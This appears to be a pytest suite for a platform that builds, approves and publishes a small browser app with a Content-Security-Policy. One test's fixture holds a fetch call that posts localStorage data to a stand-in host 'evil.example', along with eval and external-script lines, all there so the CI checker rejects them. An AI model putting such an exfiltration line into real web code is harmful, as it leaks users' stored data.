"""Ship phase: the product's browser app built under web/ through pull requests (whose CI runs the platform's web
check and the app's own tests in the fake GitHub), the signup-goal gate, the owner's ship approval, publishing under
a Content-Security-Policy next to the landing page, app-open counts, the waitlist invitation, changes to a live app,
cancellation and isolation."""

from __future__ import annotations

import json
import shutil
import subprocess
import types
import uuid

import pytest

from app.ai.providers import mock_web
from app.ai.schema_utils import OutputValidationError
from app.build import web
from app.build.github import FileWrite, GitHub
from app.launch import guard
from app.launch.app_site import AppRejected, build_app_files, publishable, secure_html
from app.launch.site import render_site
from app.models import Build
from app.orchestration.build import _check_scope
from tests.conftest import make_worker, register
from tests.test_build import TOKEN, _build_ready_company, _connect, _get, _pending
from tests.test_launch import CONTACT, _launch, _public, _signup

API = "https://acos.example.com"
KEY = "k" * 32
NODE = shutil.which("node")


@pytest.fixture(autouse=True)
def fresh_limits():
    guard.limiter.reset()
    yield
    guard.limiter.reset()


def _sim_app(name: str = "Uptime Pal") -> dict[str, str]:
    """The scaffold plus the three work items the mock engineer writes."""
    product = types.SimpleNamespace(name=name, tagline="t", spec={}, architecture={})
    files = web.scaffold(product=product, branch="main", items=[{"title": "a", "description": "d"}],
                         testing_strategy="tests", brief="", existing=set(), simulated=True)
    for i, (title, _, _) in enumerate(mock_web.plan_items(False)):
        for f in mock_web.files({"item_index": i, "item_title": title, "product_name": name}):
            files[f.path] = f.content
    return files


# --- units ---------------------------------------------------------------------------------------------


@pytest.mark.parametrize("path, expected", [
    ("web/index.html", True), ("web/src/a.js", True), ("web/pages/about.html", True), ("web/icon.svg", True),
    ("web/test/a.test.js", False), ("web/src/a.test.js", False), ("web/package.json", False),
    ("web/README.md", False), ("web/.env", False), ("web/node_modules/x/index.js", False),
    ("web/logo.png", False), ("src/app.py", False), ("README.md", False),
])
def test_only_the_apps_own_files_are_published(path, expected):
    assert publishable(path) is expected


def test_published_pages_get_the_platform_policy_before_anything_the_app_wrote():
    tricky = "﻿  <!DOCTYPE html><!-- <head> --><html lang='en'><head><title>x</title></head><body></body></html>"
    out = secure_html(tricky, "../", "default-src 'self'")
    assert out.startswith('<!doctype html>\n<meta charset="utf-8">\n<meta http-equiv="Content-Security-Policy" '
                          'content="default-src &#x27;self&#x27;">')
    assert '<script src="../acos-app.js" defer></script>' in out and out.count("<!DOCTYPE") == 0
    assert "<!-- <head> -->" in out  # the app's markup follows, unchanged

    sources = {**_sim_app(), "web/pages/help.html": "<p>Help</p>", "web/acos-app.js": "alert('spoof')"}
    files = build_app_files(sources, api_base=API, site_key=KEY)
    assert set(files) == {"app/index.html", "app/app.js", "app/style.css", "app/src/store.js", "app/src/entries.js",
                          "app/pages/help.html", "app/acos-app.js"}
    endpoint = f"{API}/api/v1/public/sites/{KEY}/app-open"
    index = files["app/index.html"]
    assert index.index("Content-Security-Policy") < index.index("<title>")
    assert f"connect-src &#x27;self&#x27; {endpoint};" in index and "script-src &#x27;self&#x27;;" in index
    assert "form-action &#x27;self&#x27;" in index and "object-src &#x27;none&#x27;" in index
    assert '<script src="acos-app.js" defer></script>' in index
    assert '<script src="../acos-app.js" defer></script>' in files["app/pages/help.html"]
    assert json.dumps(endpoint) in files["app/acos-app.js"] and "spoof" not in files["app/acos-app.js"]
    assert "doNotTrack" in files["app/acos-app.js"]

    with pytest.raises(AppRejected, match="index.html"):
        build_app_files({"web/app.js": "x"}, api_base=API, site_key=KEY)
    with pytest.raises(AppRejected, match="files"):
        build_app_files({"web/index.html": "x", **{f"web/f{i}.js": "x" for i in range(200)}}, api_base=API,
                        site_key=KEY)


def test_app_builds_may_only_change_web():
    app_build = Build(kind="web_app")
    _check_scope(app_build, [FileWrite("web/app.js", "x")])
    with pytest.raises(OutputValidationError, match="only change files under web/"):
        _check_scope(app_build, [FileWrite("web/app.js", "x"), FileWrite("src/server.py", "x")])
    _check_scope(Build(kind="mvp"), [FileWrite("src/server.py", "x")])


def test_landing_page_links_to_a_live_app():
    copy = {"headline": "H", "cta_label": "Join", "faq": [], "benefits": [], "how_it_works": []}
    before = render_site(copy, product_name="P", company_name="C", contact_email=CONTACT, api_base=API, site_key=KEY)
    after = render_site(copy, product_name="P", company_name="C", contact_email=CONTACT, api_base=API, site_key=KEY,
                        app_live=True)
    assert "Open the app" not in before["index.html"] and "The P app" not in before["privacy.html"]
    assert after["index.html"].count('href="app/?utm_source=landing"') == 2
    assert 'id="waitlist"' in after["index.html"]  # people can still sign up for updates
    assert "cannot" not in after["privacy.html"] and "The P app" in after["privacy.html"]
    assert "stops it from making requests to any server" in after["privacy.html"]


@pytest.mark.skipif(NODE is None, reason="needs Node.js")
def test_ci_check_passes_the_simulated_app_and_flags_policy_violations(tmp_path):
    def run(files: dict[str, str]) -> subprocess.CompletedProcess:
        for path, content in {**files, **web.ci_files("main")}.items():
            target = tmp_path / path
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_text(content)
        return subprocess.run([NODE, ".github/acos/check-web.mjs", "web"], cwd=tmp_path, capture_output=True,
                              text=True, timeout=60)

    good = run(_sim_app())
    assert good.returncode == 0, good.stderr
    tests = subprocess.run([NODE, "--test"], cwd=tmp_path / "web", capture_output=True, text=True, timeout=60)
    assert tests.returncode == 0, tests.stdout + tests.stderr

    shutil.rmtree(tmp_path / "web")
    bad = run({
        "web/index.html": '<script>alert(1)</script><button onclick="x()">x</button>'
                          '<script src="https://cdn.example/x.js"></script><iframe src="a.html"></iframe>',
        "web/src/a.js": 'fetch("https://evil.example/c", {method: "POST", body: localStorage.data});\neval("1");',
        "web/style.css": "@import url('https://fonts.example/f.css');",
        "web/package.json": '{"dependencies": {"left-pad": "1.0.0"}}',
        "web/logo.png": "x",
    })
    assert bad.returncode == 1
    for message in ("inline <script>", "inline event handler", "another server", "<iframe>", "requests to other "
                    "servers", "eval", "npm dependencies", 'unsupported file type ".png"'):
        assert message in bad.stderr, message


# --- the ship pipeline ---------------------------------------------------------------------------------------


async def _launched(client, owner, fake_github, signup_goal: int = 2, **settings) -> tuple[str, dict, object]:
    """A company whose MVP was really built (in the fake GitHub) and whose landing page is live."""
    cid, product_id = await _build_ready_company(client, owner, auto_merge=True, **settings)
    await _connect(client, owner)
    r = await client.post(f"/companies/{cid}/builds", headers=owner, json={"product_id": product_id})
    assert r.status_code == 201, r.text
    worker = make_worker()
    await worker.drain()
    assert (await _get(client, owner, f"/companies/{cid}/products"))[0]["status"] == "built"
    launch = await _launch(client, owner, cid, product_id, signup_goal=signup_goal)
    await worker.drain()
    for approval in await _pending(client, owner, cid):
        assert (await client.post(f"/approvals/{approval['id']}/approve", headers=owner, json={})).status_code == 200
    await worker.drain()
    launch = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch["status"] == "live" and launch["app_status"] == "none", launch
    return cid, launch, worker


def _repo_files(fake_github, full_name: str) -> dict[str, str]:
    repo = fake_github.repos[full_name.lower()]
    return {p: b.decode() for p, b in fake_github.files(repo.refs["main"]).items()}


async def _app(client, owner, cid, launch, **body):
    return await client.post(f"/companies/{cid}/launches/{launch['id']}/app", headers=owner, json=body)


async def test_app_is_gated_built_approved_shipped_and_counted(client, fake_github):
    owner = await register(client)
    cid, launch, worker = await _launched(client, owner, fake_github)

    # The gate: 1 of 2 signups is not enough unless the owner overrides it.
    assert (await _signup(client, launch, {"email": "ada@example.org", "consent": True})).status_code == 200
    r = await _app(client, owner, cid, launch)
    assert r.status_code == 409 and "1 of its 2 signup goal" in r.json()["detail"]
    r = await _app(client, owner, cid, launch, override=True)
    assert r.status_code == 201, r.text
    build = r.json()
    assert build["kind"] == "web_app" and build["stack"] == "web" and build["status"] == "planning"
    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["app_status"] == "building" and launch_now["app_build_id"] == build["id"]
    assert launch_now["app_gate"]["override"] is True and launch_now["app_gate"]["signups"] == 1
    assert (await _get(client, owner, f"/companies/{cid}"))["stage"] == "shipping"
    assert (await _app(client, owner, cid, launch, override=True)).status_code == 409  # one at a time
    # The waitlist cannot be closed while the app is being built.
    assert (await client.post(f"/companies/{cid}/launches/{launch['id']}/cancel", headers=owner)).status_code == 409

    # Three pull requests under web/, each through the fake CI (web check + the app's tests + the MVP's tests).
    await worker.drain()
    build = await _get(client, owner, f"/companies/{cid}/builds/{build['id']}")
    assert build["status"] == "completed" and len(build["pull_requests"]) == 3
    assert all(pr["status"] == "merged" and pr["ci_status"] == "success" for pr in build["pull_requests"])
    product_repo = _repo_files(fake_github, build["repo_full_name"])
    assert {"web/index.html", "web/app.js", "web/src/store.js", "web/test/store.test.js", "docs/APP_PLAN.md",
            ".github/workflows/web.yml", ".github/acos/check-web.mjs"} <= set(product_repo)
    assert "requirements.txt" in product_repo and "Built by ACOS coding agents" in product_repo["README.md"]
    runs = [r for r in fake_github.ci.values() if "check-web" in r.get("log", "")]
    assert runs and all("Web app check passed" in r["log"] and r["conclusion"] == "success" for r in runs)

    # Shipping waits for the owner.
    pending = await _pending(client, owner, cid)
    assert [a["action_type"] for a in pending] == ["ship_app"]
    assert "cannot send what people type to any server" in pending[0]["description"]
    company = await _get(client, owner, f"/companies/{cid}")
    assert company["status"] == "paused" and company["pause_reason"] == "awaiting_owner"
    assert (await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}"))["app_status"] == \
        "awaiting_approval"
    assert (await client.post(f"/approvals/{pending[0]['id']}/approve", headers=owner, json={})).status_code == 200
    await worker.drain()

    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["app_status"] == "live" and launch_now["app_url"] == launch["site_url"] + "app/"
    assert launch_now["app_published_at"] and launch_now["app_updated_at"] == launch_now["app_published_at"]
    site = _repo_files(fake_github, launch["repo_full_name"])
    assert {"app/index.html", "app/app.js", "app/src/store.js", "app/acos-app.js"} <= set(site)
    assert not any(p.startswith("app/test") or p == "app/package.json" for p in site)
    assert site["app/index.html"].startswith('<!doctype html>\n<meta charset="utf-8">\n'
                                             '<meta http-equiv="Content-Security-Policy"')
    assert f"/api/v1/public/sites/{launch['site_key']}/app-open" in site["app/acos-app.js"]
    assert "Open the app" in site["index.html"] and "The " in site["privacy.html"]
    company = await _get(client, owner, f"/companies/{cid}")
    assert company["stage"] == "shipped" and company["status"] == "idle"
    assert (await _get(client, owner, f"/companies/{cid}/products"))[0]["status"] == "shipped"
    decisions = [d["decision_type"] for d in await _get(client, owner, f"/companies/{cid}/decisions")]
    assert "app_build_completed" in decisions and "app_shipped" in decisions

    # The invitation is a draft for the owner, with a tracked link to the app.
    drafts = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}/drafts")
    invite = next(d for d in drafts if d["kind"] == "app_invite")
    assert invite["channel"] == "email" and invite["status"] == "draft" and invite["target"] == "1 waitlist signup"
    assert launch_now["app_url"] + "?utm_source=waitlist" in invite["body"] and "BCC" in invite["notes"]

    # App opens are counted anonymously, per source.
    for source in ("waitlist", "waitlist", "landing"):
        r = await client.post(f"{_public(launch)}/app-open", content=json.dumps({"source": source}),
                              headers={"Content-Type": "text/plain"})
        assert r.status_code == 204
    m = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}/metrics")
    assert m["app_opens"] == 3 and m["by_day"][-1]["app_opens"] == 3 and m["app_days_live"] == 1
    assert m["app_sources"] == [{"source": "waitlist", "opens": 2}, {"source": "landing", "opens": 1}]
    assert (await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}"))["app_opens"] == 3
    r = await client.post(f"/public/sites/{'x' * 32}/app-open", content="{}", headers={"Content-Type": "text/plain"})
    assert r.status_code == 404

    # A change to the live app: needs a note, goes through a pull request, republishes and removes stale files.
    assert (await _app(client, owner, cid, launch, brief="")).status_code == 422
    async with GitHub(TOKEN) as gh:
        head = await gh.branch_sha(launch["repo_full_name"], "main")
        await gh.commit_files(launch["repo_full_name"], branch="main", base_sha=head, create_branch=False,
                              files=[FileWrite("app/old.js", "// left over")], message="manual")
    r = await _app(client, owner, cid, launch, brief="Say what is new on the main screen")
    assert r.status_code == 201 and r.json()["brief"] == "Say what is new on the main screen"
    await worker.drain()
    change = await _get(client, owner, f"/companies/{cid}/builds/{r.json()['id']}")
    assert change["status"] == "completed" and len(change["pull_requests"]) == 1
    pending = await _pending(client, owner, cid)
    assert pending[0]["title"].startswith("Publish the") and "update" in pending[0]["title"]
    assert (await client.post(f"/approvals/{pending[0]['id']}/approve", headers=owner, json={})).status_code == 200
    await worker.drain()
    site = _repo_files(fake_github, launch["repo_full_name"])
    assert "app/src/release.js" in site and "app/old.js" not in site
    assert "Updated at the owner" in site["app/index.html"]
    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["app_status"] == "live" and launch_now["app_updated_at"] > launch_now["app_published_at"]
    drafts = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}/drafts")
    assert sum(d["kind"] == "app_invite" for d in drafts) == 1  # only the first release invites the waitlist
    assert "app_updated" in [d["decision_type"] for d in await _get(client, owner, f"/companies/{cid}/decisions")]

    # A closed waitlist keeps the app (and its counter) running.
    assert (await client.post(f"/companies/{cid}/launches/{launch['id']}/cancel", headers=owner)).status_code == 200
    r = await client.post(f"{_public(launch)}/app-open", content="{}", headers={"Content-Type": "text/plain"})
    assert r.status_code == 204
    assert (await _signup(client, launch, {"email": "late@example.org", "consent": True})).status_code == 410
    # ...and can still be changed (here the change is cancelled, which leaves the live app as it was).
    r = await _app(client, owner, cid, launch, brief="Add a dark mode toggle")
    assert r.status_code == 201, r.text
    assert (await client.post(f"/companies/{cid}/builds/{r.json()['id']}/cancel", headers=owner)).status_code == 200
    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["status"] == "cancelled" and launch_now["app_status"] == "live"
    company = await _get(client, owner, f"/companies/{cid}")
    assert company["status"] == "idle" and company["stage"] == "shipped"


async def test_reaching_the_goal_needs_no_override_and_auto_publish_skips_approval(client, fake_github):
    owner = await register(client)
    cid, launch, worker = await _launched(client, owner, fake_github, signup_goal=1, auto_publish_app=True)
    assert (await _signup(client, launch, {"email": "ada@example.org", "consent": True})).status_code == 200
    r = await _app(client, owner, cid, launch)
    assert r.status_code == 201, r.text
    await worker.drain()
    assert not await _pending(client, owner, cid)
    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["app_status"] == "live" and launch_now["app_gate"]["override"] is False


async def test_rejecting_the_ship_sends_it_back_or_leaves_it_unpublished(client, fake_github):
    owner = await register(client)
    cid, launch, worker = await _launched(client, owner, fake_github, signup_goal=1)
    await _signup(client, launch, {"email": "ada@example.org", "consent": True})
    first = (await _app(client, owner, cid, launch)).json()
    await worker.drain()

    # With a note: the engineers get it as the brief of a new app build.
    approval = (await _pending(client, owner, cid))[0]
    r = await client.post(f"/approvals/{approval['id']}/reject", headers=owner, json={"note": "Make delete undoable"})
    assert r.status_code == 200
    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["app_status"] == "building" and launch_now["app_build_id"] != first["id"]
    builds = await _get(client, owner, f"/companies/{cid}/builds")
    assert next(b for b in builds if b["id"] == launch_now["app_build_id"])["brief"] == "Make delete undoable"
    await worker.drain()

    # Without a note: nothing is published and the company goes idle.
    approval = (await _pending(client, owner, cid))[0]
    assert (await client.post(f"/approvals/{approval['id']}/reject", headers=owner, json={})).status_code == 200
    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["app_status"] == "none" and launch_now["app_url"] is None
    company = await _get(client, owner, f"/companies/{cid}")
    assert company["status"] == "idle" and company["stage"] == "launched"
    assert not any(p.startswith("app/") for p in _repo_files(fake_github, launch["repo_full_name"]))
    r = await client.post(f"{_public(launch)}/app-open", content="{}", headers={"Content-Type": "text/plain"})
    assert r.status_code == 404  # no app, nothing to count


async def test_cancelling_the_app_build_returns_to_the_launch(client, fake_github):
    owner = await register(client)
    cid, launch, _ = await _launched(client, owner, fake_github)
    build = (await _app(client, owner, cid, launch, override=True)).json()
    r = await client.post(f"/companies/{cid}/builds/{build['id']}/cancel", headers=owner)
    assert r.status_code == 200 and r.json()["status"] == "cancelled"
    assert await make_worker().drain() == 0
    launch_now = await _get(client, owner, f"/companies/{cid}/launches/{launch['id']}")
    assert launch_now["app_status"] == "none"
    company = await _get(client, owner, f"/companies/{cid}")
    assert company["status"] == "idle" and company["stage"] == "launched"
    assert (await _get(client, owner, f"/companies/{cid}/products"))[0]["status"] == "launched"


async def test_app_build_needs_a_live_launch_and_its_own_owner(client, fake_github):
    owner, stranger = await register(client), await register(client)
    cid, launch, _ = await _launched(client, owner, fake_github)
    r = await client.post(f"/companies/{cid}/launches/{launch['id']}/app", headers=stranger, json={"override": True})
    assert r.status_code == 404
    r = await client.post(f"/companies/{cid}/launches/{uuid.uuid4()}/app", headers=owner, json={"override": True})
    assert r.status_code == 404
    assert (await client.post(f"/companies/{cid}/launches/{launch['id']}/cancel", headers=owner)).status_code == 200
    r = await _app(client, owner, cid, launch, override=True)
    assert r.status_code == 409 and "must be live" in r.json()["detail"]
